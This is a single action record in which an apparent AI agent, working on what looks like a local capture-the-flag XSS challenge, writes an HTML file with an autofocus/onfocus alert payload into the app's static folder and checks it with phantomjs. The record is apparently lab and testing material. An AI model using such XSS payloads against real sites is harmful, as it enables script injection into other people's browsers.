# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, write minimal HTML to static dir and run phantomjs check.js to see if alert fires before page.open callback","directly_call_identifier":"test_phantomjs_autofocus","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"docker exec a334d8eb8a78 bash -c 'cd /python-docker \u0026\u0026 echo \"\u003chtml\u003e\u003cbody\u003e\u003cinput autofocus onfocus=alert(String.fromCharCode(88,83,83))\u003e\u003c/body\u003e\u003c/html\u003e\" \u003e static/test_af.html \u0026\u0026 echo http://localhost:5000/static/test_af.html | timeout 5 phantomjs check.js 2\u003e/dev/null'","timeout":15},"next_movements":[{"id":"trigger_xss_with_known_flag","op":"doing"}]}
```

